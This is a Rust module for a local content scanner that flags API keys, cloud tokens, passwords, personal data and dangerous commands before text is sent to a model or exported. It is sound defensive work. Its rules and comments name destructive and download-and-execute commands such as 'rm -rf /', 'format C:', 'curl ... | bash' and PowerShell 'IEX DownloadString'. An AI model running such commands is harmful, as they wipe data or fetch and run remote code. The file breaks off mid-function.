//! Sensitive content hints and pre-send / pre-export confirmation (E41).
//!
//! What a user is about to send to a model or export out of the drawing
//! may carry credentials, personal data or destructive instructions
//! copied into the document. This module is the pure, local scanner that
//! points such spots out and decides whether an action needs the user's
//! confirmation first:
//! - Nothing leaves the machine: the scanner only walks the text that
//!   the caller already holds (spec: 本地扫描，不联网、无外部请求).
//! - Every hit is a [`ContentHint`] with its category, rule, byte range
//!   and suggested action. The matched value is never echoed back: the
//!   `masked` summary only keeps a non-secret prefix (such as `sk-` or
//!   the field name) plus the length, so a dialog or a log line can show
//!   the hint without leaking the secret itself.
//! - Three families of rules can be switched off one by one through
//!   [`HintConfig::rules`]: secrets and credentials (`sk-` keys, cloud
//!   token prefixes, `Bearer` tokens, `api_key=` / `password=` style
//!   assignments), dangerous command forms (`rm -rf /`, `del /s`,
//!   disk formatting, PowerShell / curl download-and-execute) and
//!   privacy shapes (mainland mobile numbers, resident ID numbers,
//!   e-mail addresses, bank card numbers).
//! - Dangerous command rules are hints only: the scanner never runs,
//!   expands or resolves anything it finds.
//! - [`needs_confirmation`] is the confirmation policy for an action:
//!   given a [`ConfirmContext`] (action, text, config) it returns whether
//!   a send or export must ask the user first, which categories caused
//!   it and a one-line summary that carries counts, never values.
//! - Work is bounded: only the first [`MAX_SCAN_BYTES`] bytes and at most
//!   [`MAX_HINTS`] hints are kept; `ScanReport::truncated` says when a
//!   limit was reached. All rules run in linear time over the scanned
//!   bytes and every range is on a UTF-8 character boundary.
//!
//! The module depends on `std` only, so it can be registered as
//! `pub mod content_hint;` in `assistant/mod.rs` and unit-tested on its
//! own.

use std::ops::{BitOr, Range};

/// Most bytes scanned from the start of one text.
pub const MAX_SCAN_BYTES: usize = 64 * 1024;

/// Most hints kept for one scan; further hits are dropped and the
/// report is marked truncated.
pub const MAX_HINTS: usize = 64;

/// What family a hint belongs to. Order is the display order used in
/// summaries and decisions.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum HintCategory {
    /// Keys, tokens and password-like values.
    Secret,
    /// Command forms that would delete, format or download-and-run.
    DangerousCommand,
    /// Personal data: phone numbers, ID numbers, e-mail, bank cards.
    Privacy,
}

impl HintCategory {
    /// All categories in summary order.
    pub const ALL: [HintCategory; 3] = [
        HintCategory::Secret,
        HintCategory::DangerousCommand,
        HintCategory::Privacy,
    ];

    /// Short Chinese label for summaries and dialogs.
    pub const fn label(self) -> &'static str {
        match self {
            HintCategory::Secret => "密钥/凭据",
            HintCategory::DangerousCommand => "危险指令",
            HintCategory::Privacy => "隐私信息",
        }
    }

    const fn index(self) -> usize {
        match self {
            HintCategory::Secret => 0,
            HintCategory::DangerousCommand => 1,
            HintCategory::Privacy => 2,
        }
    }
}

/// A set of hint categories, used for confirmation policies.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct CategoryMask(u8);

impl CategoryMask {
    /// No category: the action never asks for confirmation.
    pub const NONE: CategoryMask = CategoryMask(0);
    pub const SECRET: CategoryMask = CategoryMask(1 << 0);
    pub const COMMAND: CategoryMask = CategoryMask(1 << 1);
    pub const PRIVACY: CategoryMask = CategoryMask(1 << 2);
    /// Every category.
    pub const ALL: CategoryMask = CategoryMask(0b111);

    /// True when `category` is part of this set.
    pub const fn contains(self, category: HintCategory) -> bool {
        self.0 & (1 << category.index() as u8) != 0
    }
}

impl BitOr for CategoryMask {
    type Output = CategoryMask;

    fn bitor(self, rhs: CategoryMask) -> CategoryMask {
        CategoryMask(self.0 | rhs.0)
    }
}

/// One detection rule.
///
/// Declaration order is also the priority when two rules match at the
/// same start offset, and the order in which rules ship in [`RuleSet`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum RuleId {
    /// `sk-` followed by a long key-shaped body (OpenAI style).
    ApiKeyPrefix,
    /// AWS `AKIA`/`ASIA`, GitHub `ghp_`/`github_pat_`, Slack `xoxb-` and
    /// Google `AIza` access tokens.
    CloudTokenPrefix,
    /// `Bearer <token>` authorization values.
    BearerToken,
    /// `api_key=`, `password:`, `token =` and similar assignments.
    KeyValueAssignment,
    /// `rm -rf /`, `del /s`, `rd /s /q`, `Remove-Item -Recurse -Force`.
    RecursiveDelete,
    /// `format C:`, `mkfs`, `diskpart ... clean`, `Format-Volume`.
    DiskFormat,
    /// PowerShell `IEX ... DownloadString`, `curl ... | bash`,
    /// `certutil -urlcache`.
    DownloadExecute,
    /// 18-digit PRC resident ID number with a valid check digit.
    ResidentId,
    /// 11-digit mainland mobile number (`1[3-9]` prefix).
    Mobile,
    /// E-mail address shape.
    Email,
    /// 16-19 digit bank card number that passes the Luhn check.
    BankCard,
}

impl RuleId {
    /// Every rule, in declaration order.
    pub const ALL: [RuleId; 11] = [
        RuleId::ApiKeyPrefix,
        RuleId::CloudTokenPrefix,
        RuleId::BearerToken,
        RuleId::KeyValueAssignment,
        RuleId::RecursiveDelete,
        RuleId::DiskFormat,
        RuleId::DownloadExecute,
        RuleId::ResidentId,
        RuleId::Mobile,
        RuleId::Email,
        RuleId::BankCard,
    ];

    const fn bit(self) -> u16 {
        1u16 << (self as u16)
    }

    /// The family this rule reports under.
    pub const fn category(self) -> HintCategory {
        match self {
            RuleId::ApiKeyPrefix
            | RuleId::CloudTokenPrefix
            | RuleId::BearerToken
            | RuleId::KeyValueAssignment => HintCategory::Secret,
            RuleId::RecursiveDelete | RuleId::DiskFormat | RuleId::DownloadExecute => {
                HintCategory::DangerousCommand
            }
            RuleId::ResidentId | RuleId::Mobile | RuleId::Email | RuleId::BankCard => {
                HintCategory::Privacy
            }
        }
    }

    /// One-sentence suggestion shown with the hint. Hints never act on
    /// their own; for command forms the advice says so explicitly.
    pub const fn advice(self) -> &'static str {
        match self {
            RuleId::ApiKeyPrefix => "疑似 API 密钥：发送或导出前请移除或替换，不要粘贴到外部服务。",
            RuleId::CloudTokenPrefix => {
                "疑似云服务访问令牌：发送或导出前请移除该令牌，必要时在服务端吊销。"
            }
            RuleId::BearerToken => "疑似 Bearer 令牌：发送或导出前请移除 Authorization 凭据。",
            RuleId::KeyValueAssignment => "疑似口令或密钥字段：发送或导出前请检查并脱敏该值。",
            RuleId::RecursiveDelete => {
                "包含递归删除类指令：仅作本地提示，不会执行；发送或导出前请确认。"
            }
            RuleId::DiskFormat => {
                "包含磁盘格式化类指令：仅作本地提示，不会执行；发送或导出前请确认。"
            }
            RuleId::DownloadExecute => {
                "包含下载并执行类指令：仅作本地提示，不会执行；发送或导出前请确认。"
            }
            RuleId::ResidentId => "疑似身份证号：发送或导出前请确认是否需要脱敏。",
            RuleId::Mobile => "疑似手机号：发送或导出前请确认是否需要脱敏。",
            RuleId::Email => "疑似邮箱地址：发送或导出前请确认是否需要脱敏。",
            RuleId::BankCard => "疑似银行卡号：发送或导出前请确认是否需要脱敏。",
        }
    }
}

/// A set of enabled rules. The default is [`RuleSet::ALL`]; a rule that
/// misfires for a user's document style can be removed with
/// [`RuleSet::without`] or a whole family with
/// [`RuleSet::without_category`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct RuleSet(u16);

impl RuleSet {
    /// No rules: scanning always comes back clean.
    pub const NONE: RuleSet = RuleSet(0);
    /// Every rule is on.
    pub const ALL: RuleSet = RuleSet((1u16 << RuleId::ALL.len()) - 1);

    /// True when `rule` is enabled.
    pub const fn contains(self, rule: RuleId) -> bool {
        self.0 & rule.bit() != 0
    }

    /// Enable `rule`.
    pub const fn with(self, rule: RuleId) -> RuleSet {
        RuleSet(self.0 | rule.bit())
    }

    /// Disable `rule`.
    pub const fn without(self, rule: RuleId) -> RuleSet {
        RuleSet(self.0 & !rule.bit())
    }

    /// Disable every rule of `category`.
    pub fn without_category(self, category: HintCategory) -> RuleSet {
        let mut set = self;
        for rule in RuleId::ALL {
            if rule.category() == category {
                set = set.without(rule);
            }
        }
        set
    }
}

/// Rule switches and confirmation policy.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HintConfig {
    /// Which rules run. Default: all of them.
    pub rules: RuleSet,
    /// Categories that make a send ask for confirmation first. Default:
    /// all categories; set to [`CategoryMask::NONE`] to never ask.
    pub confirm_send: CategoryMask,
    /// Categories that make an export ask for confirmation first.
    /// Default: all categories.
    pub confirm_export: CategoryMask,
}

impl Default for HintConfig {
    fn default() -> Self {
        HintConfig {
            rules: RuleSet::ALL,
            confirm_send: CategoryMask::ALL,
            confirm_export: CategoryMask::ALL,
        }
    }
}

/// One detected risk inside the scanned text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ContentHint {
    /// The rule that fired.
    pub rule: RuleId,
    /// The family of `rule`.
    pub category: HintCategory,
    /// Byte offset of the match start in the scanned text.
    pub start: usize,
    /// Byte offset just past the match end in the scanned text.
    pub end: usize,
    /// Redacted summary for display. It never contains the complete
    /// matched value: secrets keep only a known public prefix and their
    /// length, privacy values keep one leading character and their
    /// length, commands keep only a generic description.
    pub masked: String,
    /// Suggested action; see [`RuleId::advice`].
    pub advice: &'static str,
}

impl ContentHint {
    /// The match range as a `Range<usize>` of byte offsets.
    pub fn range(&self) -> Range<usize> {
        self.start..self.end
    }
}

/// The result of one scan.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct ScanReport {
    /// Hints sorted by position; ranges never overlap.
    pub hints: Vec<ContentHint>,
    /// Bytes actually scanned (`<= MAX_SCAN_BYTES`).
    pub scanned_bytes: usize,
    /// True when the text was longer than [`MAX_SCAN_BYTES`] or more
    /// than [`MAX_HINTS`] hints were found, so the scan is partial.
    pub truncated: bool,
}

impl ScanReport {
    /// True when nothing was found.
    pub fn is_clean(&self) -> bool {
        self.hints.is_empty()
    }

    /// Number of hints of one category.
    pub fn count(&self, category: HintCategory) -> usize {
        self.hints
            .iter()
            .filter(|hint| hint.category == category)
            .count()
    }

    /// Categories present in the report, in summary order.
    pub fn categories(&self) -> Vec<HintCategory> {
        HintCategory::ALL
            .iter()
            .copied()
            .filter(|&category| self.count(category) > 0)
            .collect()
    }

    /// One-line Chinese summary with counts only; empty when clean.
    pub fn summary(&self) -> String {
        let counts = category_counts(&self.hints, CategoryMask::ALL);
        if counts.is_empty() {
            return String::new();
        }
        format!("检测到敏感内容：{}。", count_parts(&counts))
    }
}

/// The action that is about to leave the app.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ConfirmAction {
    /// Send text to the assistant or a model provider.
    Send,
    /// Export the drawing or its text (PDF copy, page export).
    Export,
}

impl ConfirmAction {
    const fn before_label(self) -> &'static str {
        match self {
            ConfirmAction::Send => "发送前",
            ConfirmAction::Export => "导出前",
        }
    }
}

/// What [`needs_confirmation`] looks at.
#[derive(Debug, Clone, Copy)]
pub struct ConfirmContext<'a> {
    /// The action about to happen.
    pub action: ConfirmAction,
    /// The text that would be sent or exported.
    pub text: &'a str,
    /// Rule switches and confirmation policy.
    pub config: &'a HintConfig,
}

impl<'a> ConfirmContext<'a> {
    /// Build a context for `action` over `text` with `config`.
    pub fn new(action: ConfirmAction, text: &'a str, config: &'a HintConfig) -> Self {
        ConfirmContext {
            action,
            text,
            config,
        }
    }
}

/// The confirmation answer for one action.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfirmationDecision {
    /// True when the user must confirm before the action proceeds.
    pub required: bool,
    /// The action this decision was made for.
    pub action: ConfirmAction,
    /// Distinct categories that require confirmation, in summary order.
    /// Empty when `required` is false.
    pub categories: Vec<HintCategory>,
    /// Every hint found in the text (masked, never raw values), whether
    /// or not its category gates this action.
    pub hints: Vec<ContentHint>,
    /// Dialog text with category counts and no values; empty when
    /// confirmation is not required.
    pub summary: String,
}

impl HintConfig {
    /// Scan `text` with this configuration.
    pub fn scan(&self, text: &str) -> ScanReport {
        scan_with(text, self)
    }

    /// Shortcut for [`needs_confirmation`] with this configuration.
    pub fn needs_confirmation(&self, action: ConfirmAction, text: &str) -> ConfirmationDecision {
        needs_confirmation(&ConfirmContext {
            action,
            text,
            config: self,
        })
    }
}

/// Scan `text` with the default configuration.
pub fn scan(text: &str) -> ScanReport {
    scan_with(text, &HintConfig::default())
}

/// Scan `text` locally with the rules and length limits of this module.
///
/// No network, file system or process access happens here. Only the
/// first [`MAX_SCAN_BYTES`] bytes are read; a longer text is reported
/// with `truncated = true`. At most [`MAX_HINTS`] hints are returned.
pub fn scan_with(text: &str, config: &HintConfig) -> ScanReport {
    let mut end = text.len().min(MAX_SCAN_BYTES);
    while end > 0 && !text.is_char_boundary(end) {
        end -= 1;
    }
    let scanned = &text[..end];
    let buf = scanned.as_bytes();
    let mut truncated = end < text.len();
    let lower: Vec<u8> = buf.iter().map(|b| b.to_ascii_lowercase()).collect();
    let rules = config.rules;
    let mut candidates: Vec<Candidate> = Vec::new();

    if rules.contains(RuleId::ApiKeyPrefix) {
        scan_api_keys(buf, &mut candidates);
    }
    if rules.contains(RuleId::CloudTokenPrefix) {
        scan_cloud_tokens(buf, &mut candidates);
    }
    if rules.contains(RuleId::BearerToken) {
        scan_bearer(&lower, &mut candidates);
    }
    if rules.contains(RuleId::KeyValueAssignment) {
        scan_key_value(scanned, &lower, &mut candidates);
    }
    if rules.contains(RuleId::RecursiveDelete) {
        scan_recursive_delete(&lower, &mut candidates);
    }
    if rules.contains(RuleId::DiskFormat) {
        scan_disk_format(&lower, &mut candidates);
    }
    if rules.contains(RuleId::DownloadExecute) {
        scan_download_execute(&lower, &mut candidates);
    }
    if rules.contains(RuleId::ResidentId) {
        scan_resident_ids(buf, scanned, &mut candidates);
    }
    if rules.contains(RuleId::Mobile) {
        scan_mobiles(buf, scanned, &mut candidates);
    }
    if rules.contains(RuleId::Email) {
        scan_emails(buf, &mut candidates);
    }
    if rules.contains(RuleId::BankCard) {
        scan_bank_cards(buf, scanned, &mut candidates);
    }

    // Earlier hits win; on the same start offset the rule declared first
    // wins. A later hint that overlaps an accepted one is dropped so a
    // single secret never produces a second, noisier hint.
    candidates.sort_by_key(|candidate| (candidate.start, candidate.rule as u8));
    let mut hints: Vec<ContentHint> = Vec::new();
    let mut last_end = 0usize;
    for candidate in candidates {
        if hints.len() >= MAX_HINTS {
            truncated = true;
            break;
        }
        if candidate.start < last_end {
            continue;
        }
        last_end = candidate.end;
        hints.push(ContentHint {
            rule: candidate.rule,
            category: candidate.rule.category(),
            start: candidate.start,
            end: candidate.end,
            masked: candidate.masked,
            advice: candidate.rule.advice(),
        });
    }
    ScanReport {
        hints,
        scanned_bytes: end,
        truncated,
    }
}

/// Decide whether `context.action` must be confirmed by the user.
///
/// The text is scanned with `context.config`; the action's category mask
/// (`confirm_send` or `confirm_export`) selects which hits require
/// confirmation. The returned summary lists category counts only and is
/// empty when no confirmation is needed.
pub fn needs_confirmation(context: &ConfirmContext<'_>) -> ConfirmationDecision {
    let report = scan_with(context.text, context.config);
    let mask = match context.action {
        ConfirmAction::Send => context.config.confirm_send,
        ConfirmAction::Export => context.config.confirm_export,
    };
    let counts = category_counts(&report.hints, mask);
    let required = !counts.is_empty();
    let categories: Vec<HintCategory> = counts.iter().map(|(category, _)| *category).collect();
    let summary = if required {
        let total: usize = counts.iter().map(|(_, count)| *count).sum();
        format!(
            "{}需要确认：检测到 {}，共 {} 处。",
            context.action.before_label(),
            count_parts(&counts),
            total
        )
    } else {
        String::new()
    };
    ConfirmationDecision {
        required,
        action: context.action,
        categories,
        hints: report.hints,
        summary,
    }
}

/// A hint before overlap resolution.
struct Candidate {
    rule: RuleId,
    start: usize,
    end: usize,
    masked: String,
}

impl Candidate {
    fn new(rule: RuleId, start: usize, end: usize, masked: String) -> Candidate {
        Candidate {
            rule,
            start,
            end,
            masked,
        }
    }
}

fn category_counts(hints: &[ContentHint], mask: CategoryMask) -> Vec<(HintCategory, usize)> {
    let mut counts = [0usize; 3];
    for hint in hints {
        if mask.contains(hint.category) {
            counts[hint.category.index()] += 1;
        }
    }
    HintCategory::ALL
        .iter()
        .copied()
        .filter_map(|category| {
            let count = counts[category.index()];
            (count > 0).then_some((category, count))
        })
        .collect()
}

fn count_parts(counts: &[(HintCategory, usize)]) -> String {
    counts
        .iter()
        .map(|(category, count)| format!("{} {} 处", category.label(), count))
        .collect::<Vec<String>>()
        .join("、")
}

// ---------------------------------------------------------------------
// Shared byte helpers. All rules work on the scanned ASCII-compatible
// bytes: a multi-byte UTF-8 character never contains an ASCII byte, so
// matching ASCII bytes can never cut a character in half.
// ---------------------------------------------------------------------

fn is_word(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn is_token(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'-'
}

fn boundary_before(buf: &[u8], pos: usize) -> bool {
    pos == 0 || !buf[pos - 1].is_ascii_alphanumeric()
}

fn boundary_after(buf: &[u8], pos: usize) -> bool {
    pos >= buf.len() || !buf[pos].is_ascii_alphanumeric()
}

fn skip_spaces(bytes: &[u8], mut pos: usize) -> usize {
    while pos < bytes.len() && (bytes[pos] == b' ' || bytes[pos] == b'\t') {
        pos += 1;
    }
    pos
}

/// True when `word` (lower-case) sits at `pos` with word boundaries on
/// both sides.
fn word_at(hay: &[u8], pos: usize, word: &[u8]) -> bool {
    if pos + word.len() > hay.len() || &hay[pos..pos + word.len()] != word {
        return false;
    }
    if pos > 0 && is_word(hay[pos - 1]) {
        return false;
    }
    let after = pos + word.len();
    after >= hay.len() || !is_word(hay[after])
}

/// First occurrence of `word` (lower-case) in `from..limit` with word
/// boundaries on both sides.
fn find_word_from(hay: &[u8], word: &[u8], from: usize, limit: usize) -> Option<usize> {
    let limit = limit.min(hay.len());
    if word.is_empty() || from >= limit {
        return None;
    }
    let mut pos = from;
    while pos + word.len() <= limit {
        if &hay[pos..pos + word.len()] == word && word_at(hay, pos, word) {
            return Some(pos);
        }
        pos += 1;
    }
    None
}

// ---------------------------------------------------------------------
// Secrets and credentials.
// ---------------------------------------------------------------------

/// Shortest key body accepted after `sk-`; shorter forms are prose or
/// identifiers such as `sk-short`.
const SK_MIN_BODY: usize = 16;

fn scan_api_keys(buf: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i + 3 <= buf.len() {
        if &buf[i..i + 3] == b"sk-" && (i == 0 || !is_token(buf[i - 1])) {
            let body_start = i + 3;
            let mut j = body_start;
            while j < buf.len() && is_token(buf[j]) {
                j += 1;
            }
            let body = &buf[body_start..j];
            let has_digit = body.iter().any(|b| b.is_ascii_digit());
            let has_alpha = body.iter().any(|b| b.is_ascii_alphabetic());
            if body.len() >= SK_MIN_BODY && has_digit && has_alpha {
                let masked = format!("sk-***（{} 字符）", j - i);
                out.push(Candidate::new(RuleId::ApiKeyPrefix, i, j, masked));
                i = j;
                continue;
            }
        }
        i += 1;
    }
}

fn scan_cloud_tokens(buf: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < buf.len() {
        if i == 0 || !is_token(buf[i - 1]) {
            if let Some((end, label)) = cloud_token_at(buf, i) {
                let masked = format!("{}***（{} 字符）", label, end - i);
                out.push(Candidate::new(RuleId::CloudTokenPrefix, i, end, masked));
                i = end;
                continue;
            }
        }
        i += 1;
    }
}

/// Recognise a cloud access token starting at `i`; returns its end and
/// the public prefix kept in the masked summary.
fn cloud_token_at(buf: &[u8], i: usize) -> Option<(usize, &'static str)> {
    let rest = &buf[i..];

    // AWS access key id: AKIA/ASIA + 16 upper-case alphanumerics.
    if rest.starts_with(b"AKIA") || rest.starts_with(b"ASIA") {
        let end = i + 20;
        if buf.len() >= end
            && buf[i + 4..end]
                .iter()
                .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit())
            && (end == buf.len() || !is_word(buf[end]))
        {
            let label = if rest.starts_with(b"AKIA") {
                "AKIA"
            } else {
                "ASIA"
            };
            return Some((end, label));
        }
    }

    // GitHub tokens: ghp_/gho_/ghu_/ghs_/ghr_ and github_pat_.
    let github_prefixes: [(&[u8], &str); 6] = [
        (b"github_pat_", "github_pat_"),
        (b"ghp_", "ghp_"),
        (b"gho_", "gho_"),
        (b"ghu_", "ghu_"),
        (b"ghs_", "ghs_"),
        (b"ghr_", "ghr_"),
    ];
    for (prefix, label) in github_prefixes {
        if rest.starts_with(prefix) {
            let body_start = i + prefix.len();
            let allow_underscore = prefix == &b"github_pat_"[..];
            let mut j = body_start;
            while j < buf.len()
                && (buf[j].is_ascii_alphanumeric() || (allow_underscore && buf[j] == b'_'))
            {
                j += 1;
            }
            if j - body_start >= 20 && (j == buf.len() || !is_word(buf[j])) {
                return Some((j, label));
            }
        }
    }

    // Slack tokens: xox?- followed by at least 12 token bytes with a digit.
    let slack_prefixes: [(&[u8], &str); 5] = [
        (b"xoxb-", "xoxb-"),
        (b"xoxp-", "xoxp-"),
        (b"xoxa-", "xoxa-"),
        (b"xoxr-", "xoxr-"),
        (b"xoxs-", "xoxs-"),
    ];
    for (prefix, label) in slack_prefixes {
        if rest.starts_with(prefix) {
            let body_start = i + prefix.len();
            let mut j = body_start;
            while j < buf.len() && is_token(buf[j]) {
                j += 1;
            }
            let body = &buf[body_start..j];
            if body.len() >= 12 && body.iter().any(|b| b.is_ascii_digit()) {
                return Some((j, label));
            }
        }
    }

    // Google API key: AIza + at least 20 token bytes.
    if rest.starts_with(b"AIza") {
        let body_start = i + 4;
        let mut j = body_start;
        while j < buf.len() && is_token(buf[j]) {
            j += 1;
        }
        if j - body_start >= 20 {
            return Some((j, "AIza"));
        }
    }

    None
}

fn is_bearer_token_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'~' | b'+' | b'/' | b'-' | b'=')
}

fn scan_bearer(lower: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i + 6 <= lower.len() {
        if &lower[i..i + 6] == b"bearer" && word_at(lower, i, b"bearer") {
            let after_word = i + 6;
            let token_start = skip_spaces(lower, after_word);
            if token_start > after_word {
                let mut token_end = token_start;
                while token_end < lower.len() && is_bearer_token_byte(lower[token_end]) {
                    token_end += 1;
                }
                // A sentence-ending period is punctuation, not token data.
                while token_end > token_start && lower[token_end - 1] == b'.' {
                    token_end -= 1;
                }
                let token = &lower[token_start..token_end];
                let has_digit = token.iter().any(|b| b.is_ascii_digit());
                let has_alpha = token.iter().any(|b| b.is_ascii_alphabetic());
                if token.len() >= 16 && has_digit && has_alpha {
                    let masked = format!("Bearer ***（{} 字符）", token_end - token_start);
                    out.push(Candidate::new(RuleId::BearerToken, i, token_end, masked));
                    i = token_end;
                    continue;
                }
            }
        }
        i += 1;
    }
}

/// Key names for `name=value` / `name: value` assignments, longest
/// first so `client_secret` wins over `secret` and `refresh_token` over
/// `token`.
const ASSIGNMENT_KEYS: [&str; 15] = [
    "client_secret",
    "refresh_token",
    "access_token",
    "private_key",
    "secret_key",
    "access_key",
    "auth_token",
    "api_key",
    "api-key",
    "apikey",
    "password",
    "passwd",
    "pwd",
    "token",
    "secret",
];

fn is_assignment_delimiter(b: u8) -> bool {
    b.is_ascii_whitespace()
        || b >= 0x80
        || matches!(
            b,
            b',' | b';' | b'&' | b')' | b']' | b'}' | b'"' | b'\'' | b'<' | b'>' | b'`' | b'|'
        )
}

/// True for values that are obviously masked, templated or example text
/// rather than a real secret (`***`, `$KEY`, `your_api_key`, `example`).
fn is_placeholder_value(value: &[u8]) -> bool {
    if value.is_empty() {
        return true;
    }
    if value
        .iter()
        .all(|&b| matches!(b, b'*' | b'x' | b'.' | b'-' | b'_' | b'?' | b'#'))
    {
        return true;
    }
    if matches!(value[0], b'$' | b'{' | b'%' | b'<' | b'@') {
        return true;
    }
    const PLACEHOLDERS: [&[u8]; 10] = [
        b"none",
        b"null",
        b"nil",
        b"todo",
        b"example",
        b"changeme",
        b"redacted",
        b"placeholder",
        b"undefined",
        b"your",
    ];
    for placeholder in PLACEHOLDERS {
        if value
            .windows(placeholder.len())
            .any(|window| window == placeholder)
        {
            return true;
        }
    }
    false
}

/// Match an assignment whose key starts at `i`. Returns the rule end
/// (after the closing quote for quoted values), the canonical key name,
/// the value byte range (inside the quotes) and whether it was quoted.
fn assignment_at(lower: &[u8], i: usize) -> Option<(usize, &'static str, usize, usize, bool)> {
    for &key in &ASSIGNMENT_KEYS {
        let key_bytes = key.as_bytes();
        if !lower[i..].starts_with(key_bytes) {
            continue;
        }
        // `tokenizer=` is not `token=`.
        let after_key = i + key_bytes.len();
        if after_key < lower.len() && lower[after_key].is_ascii_alphanumeric() {
            continue;
        }
        let mut p = skip_spaces(lower, after_key);
        if p >= lower.len() || !(lower[p] == b'=' || lower[p] == b':') {
            continue;
        }
        p += 1;
        p = skip_spaces(lower, p);
        if p >= lower.len() {
            continue;
        }
        // `api_key == value` is a comparison, not an assignment.
        if lower[p] == b'=' {
            continue;
        }
        let (value_start, value_end, end, quoted) = if lower[p] == b'"' || lower[p] == b'\'' {
            let quote = lower[p];
            let start = p + 1;
            let mut q = start;
            while q < lower.len() && lower[q] != quote && lower[q] != b'\n' && lower[q] != b'\r' {
                q += 1;
            }
            if q >= lower.len() || lower[q] != quote {
                continue;
            }
            (start, q, q + 1, true)
        } else {
            let start = p;
            let mut q = start;
            while q < lower.len() && !is_assignment_delimiter(lower[q]) {
                q += 1;
            }
            (start, q, q, false)
        };
        let value = &lower[value_start..value_end];
        let min_len = if matches!(key, "password" | "passwd" | "pwd") {
            4
        } else {
            6
        };
        if value.len() < min_len || is_placeholder_value(value) {
            continue;
        }
        return Some((end, key, value_start, value_end, quoted));
    }
    None
}

fn scan_key_value(scanned: &str, lower: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < lower.len() {
        // `OPENAI_API_KEY` is allowed (the key follows `_`), `mytoken` is
        // not (`token` follows a letter).
        let prev_ok = i == 0 || !lower[i - 1].is_ascii_alphanumeric();
        if prev_ok {
            if let Some((end, key, value_start, value_end, quoted)) = assignment_at(lower, i) {
                let value_chars = scanned[value_start..value_end].chars().count();
                let masked = if quoted {
                    format!("{}=\"***\"（{} 字符）", key, value_chars)
                } else {
                    format!("{}=***（{} 字符）", key, value_chars)
                };
                out.push(Candidate::new(RuleId::KeyValueAssignment, i, end, masked));
                i = end;
                continue;
            }
        }
        i += 1;
    }
}

// ---------------------------------------------------------------------
// Dangerous command forms. These only describe what was found; nothing
// is executed, expanded or fetched.
// ---------------------------------------------------------------------

const DELETE_ADVICE_MASK: &str = "递归删除类指令（仅提示，不执行）";
const FORMAT_ADVICE_MASK: &str = "磁盘格式化类指令（仅提示，不执行）";
const DOWNLOAD_ADVICE_MASK: &str = "下载并执行类指令（仅提示，不执行）";

fn scan_recursive_delete(lower: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < lower.len() {
        let end = if word_at(lower, i, b"rm") {
            rm_delete_end(lower, i)
        } else if word_at(lower, i, b"del") {
            windows_delete_end(lower, i, 3)
        } else if word_at(lower, i, b"rd") {
            windows_delete_end(lower, i, 2)
        } else if word_at(lower, i, b"rmdir") {
            windows_delete_end(lower, i, 5)
        } else if word_at(lower, i, b"remove-item") {
            remove_item_end(lower, i)
        } else {
            None
        };
        if let Some(end) = end {
            out.push(Candidate::new(
                RuleId::RecursiveDelete,
                i,
                end,
                DELETE_ADVICE_MASK.to_string(),
            ));
            i = end;
            continue;
        }
        i += 1;
    }
}

/// `rm -rf /`, `rm -fr ~`, `rm -r -f $HOME`, `rm -rf /*`.
fn rm_delete_end(lower: &[u8], start: usize) -> Option<usize> {
    let mut p = skip_spaces(lower, start + 2);
    if p == start + 2 {
        return None;
    }
    let mut has_r = false;
    let mut has_f = false;
    let mut saw_flag = false;
    let mut no_preserve_root = false;
    loop {
        if p >= lower.len() || lower[p] != b'-' {
            break;
        }
        let mut q = p + 1;
        while q < lower.len() && (lower[q].is_ascii_alphabetic() || lower[q] == b'-') {
            q += 1;
        }
        let flag = &lower[p..q];
        if flag == b"--" {
            break;
        }
        if flag == b"--recursive" {
            has_r = true;
        } else if flag == b"--force" {
            has_f = true;
        } else if flag == b"--no-preserve-root" {
            no_preserve_root = true;
        } else if flag.len() > 1 && !flag[1..].contains(&b'-') {
            for &letter in &flag[1..] {
                match letter {
                    b'r' => has_r = true,
                    b'f' => has_f = true,
                    _ => {}
                }
            }
        } else {
            break;
        }
        saw_flag = true;
        let next = skip_spaces(lower, q);
        if next == q {
            break;
        }
        p = next;
    }
    if !saw_flag || !(no_preserve_root || (has_r && has_f)) {
        return None;
    }
    // The target must be root-like: `/...`, `~`, `*` or `$HOME`.
    if p >= lower.len() {
        return None;
    }
    let target = p;
    let root_like = match lower[target] {
        b'/' | b'~' | b'*' => true,
        b'$' => lower[target..].starts_with(b"$home"),
        _ => false,
    };
    if !root_like && !no_preserve_root {
        return None;
    }
    let mut end = target;
    while end < lower.len()
        && !lower[end].is_ascii_whitespace()
        && !matches!(lower[end], b'"' | b'\'' | b';' | b'|' | b'&')
    {
        end += 1;
    }
    Some(end)
}

/// `del /s`, `del /q /s /f`, `rd /s /q`, `rmdir /s /q`: needs a `/s`
/// flag right after the command word.
fn windows_delete_end(lower: &[u8], start: usize, word_len: usize) -> Option<usize> {
    let mut p = start + word_len;
    let after_word = p;
    let spaced = skip_spaces(lower, p);
    if spaced == after_word {
        return None;
    }
    p = spaced;
    let mut has_s = false;
    let mut last_flag_end = p;
    while p < lower.len() && lower[p] == b'/' {
        let mut q = p + 1;
        while q < lower.len() && lower[q].is_ascii_alphabetic() {
            q += 1;
        }
        if q == p + 1 {
            break;
        }
        if &lower[p + 1..q] == b"s" {
            has_s = true;
        }
        last_flag_end = q;
        let next = skip_spaces(lower, q);
        if next == q {
            break;
        }
        p = next;
    }
    has_s.then_some(last_flag_end)
}

/// `Remove-Item -Recurse -Force ...` on one line.
fn remove_item_end(lower: &[u8], start: usize) -> Option<usize> {
    let line_end = lower[start..]
        .iter()
